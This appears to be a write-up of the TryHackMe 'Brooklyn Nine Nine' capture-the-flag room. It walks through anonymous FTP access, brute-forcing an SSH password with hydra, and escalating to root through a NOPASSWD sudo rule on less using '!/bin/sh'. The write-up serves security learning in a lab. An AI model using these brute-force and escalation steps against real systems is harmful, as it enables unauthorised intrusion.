# Brooklyn Nine Nine

- Room: [tryhackme.com/room/brooklynninenine](https://tryhackme.com/room/brooklynninenine)

Step 1:

As always, it starts with nmap.

```bash
nmap -sV -sC -Pn  10.113.162.50
```

![the nmap scan showing anonymous FTP, SSH and the note_to_jake.txt file](images/01-nmap.png)

now we try to log in with the ftp port

```bash
ftp  10.113.162.50
```

username and password = Anonymous

so, we log in

do ls -l

you can see the file note_to_jake.txt

now download the file and open it on your OS

```bash
get note_to_jake.txt

cat note_to_jake.txt
```

you can see something

From Amy,

Jake please change your password. It is too weak and holt will be mad if someone hacks into the nine nine

ok, we know the username is Jake

try to find the password with hydra

```bash
hydra -l jake -P /usr/share/wordlists/rockyou.txt  ssh://10.113.162.50
```

![hydra finding the password for jake](images/02-hydra.png)

now, log in with the password and username

```bash
ssh jake@10.113.162.50
```

For SSH, you need to read the hint carefully; it will show you the correct user.

## Privilege Escalation – Sudo Misconfiguration

After gaining SSH access as the user jake, I checked the available sudo permissions using:

```bash
sudo -l
```

![sudo -l showing jake can run /usr/bin/less as root without a password](images/03-sudo-l.png)

The output showed that Jake could run /usr/bin/less as root without entering a password (NOPASSWD).

I used this permission to execute less with elevated privileges:

```bash
sudo less /etc/profile
```

Since less supports executing shell commands using !, I entered:

```bash
!/bin/sh
```

This opened a shell with root privileges.

Finally, I verified my privileges using:

```bash
whoami
```

result: root

now, search for the user flag

```bash
find /home -name user.txt 2>/dev/null
```

now that you have root, you can see the root flag

```bash
find / -name root.txt 2>/dev/null
```

/root/root.txt

```bash
cat /root/root.txt
```

- Creator : Fsociety2006 --
  Congratulations on rooting Brooklyn Nine Nine
  Here is the flag: *****************

Enjoy!!
